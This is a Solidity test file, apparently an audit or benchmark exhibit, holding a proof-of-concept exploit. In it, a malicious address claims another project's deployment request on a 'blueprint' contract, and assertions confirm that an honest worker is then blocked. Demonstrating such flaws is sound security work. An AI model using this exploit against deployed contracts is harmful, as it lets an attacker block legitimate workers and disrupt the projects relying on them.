// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_509_L07_r1 is ExhibitHarness {
    function _createDeployment(bytes32 pid) private returns (bytes32 req) {
        req = blueprint.createProjectIDAndDeploymentRequest(
            pid,
            "base64Proposal",
            "https://server.example"
        );
    }

    function _submitData(bytes32 pid, bytes32 req) private pure returns (bytes memory) {
        return abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        address honest = address(0xCAFE);
        address malicious = address(0xBEEF);

        bytes32 pidA = keccak256("projectA");
        bytes32 pidB = keccak256("projectB");

        bytes32 reqA = _createDeployment(pidA);

        vm.startPrank(honest);
        bool okBefore = _probe("honestWorkerSubmit", address(blueprint), _submitData(pidA, reqA));
        vm.stopPrank();
        assertTrue(okBefore, "honest worker should submit before attack");

        bytes32 reqB = _createDeployment(pidB);

        vm.prank(malicious);
        bool maliciousPicked = blueprint.submitDeploymentRequest(pidB, reqB);
        assertTrue(maliciousPicked, "malicious pickup failed");

        vm.startPrank(honest);
        bool okAfter = _probe("honestWorkerSubmit", address(blueprint), _submitData(pidB, reqB));
        vm.stopPrank();
        assertFalse(okAfter, "honest worker should be blocked after malicious pickup");
    }
}
